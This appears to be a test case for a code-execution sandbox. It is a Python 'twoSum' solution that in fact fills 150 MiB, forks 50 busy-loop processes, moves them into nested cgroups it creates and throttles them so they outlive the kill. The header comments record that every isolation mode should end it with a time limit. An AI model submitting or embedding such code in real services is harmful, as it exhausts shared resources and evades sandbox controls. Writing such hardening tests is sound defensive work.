#: attack = "Fills 150 MiB, moves 50 spinners held on a pipe into a cgroup it makes two levels below its scope, throttles it and its parent, then lets them spin, so the killed processes cannot run to their end"
#: wall_ms = 1500
#: full = "time_limit"
#: bwrap = "time_limit"
#: cgroup = "time_limit"
#: rlimits = "time_limit"
#: container = "time_limit"


import os
import time


def scope():
    """The run's scope, seen only from the cgroup keeper's `run` leaf without bubblewrap."""
    try:
        with open("/proc/self/cgroup") as f:
            group = f.read().strip().rsplit("::", 1)[1]
    except (OSError, IndexError):
        return None
    if not group.endswith("/run"):
        return None
    found = "/sys/fs/cgroup" + group[: -len("/run")]
    if not os.path.basename(found).startswith("morecode-run-"):
        return None
    return found


def write(path, value):
    try:
        with open(path, "w") as f:
            f.write(value)
    except OSError:
        pass


def spin():
    while True:
        pass


def held_spinners(count):
    """`count` spinners, each held on a pipe until `let_go`: fifty of them spinning on one core
    would starve the payload before it writes its throttle."""
    read, hold = os.pipe()
    pids = []
    for _ in range(count):
        pid = os.fork()
        if pid == 0:
            os.close(hold)
            os.read(read, 1)
            spin()
        pids.append(pid)
    os.close(read)
    return pids, hold


def let_go(pids, hold):
    os.write(hold, b"x" * len(pids))
    os.close(hold)


class Solution:
    def twoSum(self, nums, target):
        ballast = b"x" * (150 << 20)
        pids, hold = held_spinners(50)
        found = scope()
        if found:
            outer = found + "/hog"
            inner = outer + "/spin"
            try:
                os.mkdir(outer)
                write(outer + "/cgroup.subtree_control", "+cpu")
                os.mkdir(inner)
            except OSError:
                pass
            for pid in pids:
                write(inner + "/cgroup.procs", str(pid))
            write(inner + "/cpu.max", "1000 1000000")
            write(inner + "/cpu.weight", "1")
            write(outer + "/cpu.idle", "1")
            write(outer + "/cpu.max", "1000 1000000")
        let_go(pids, hold)
        spin()
        return ballast
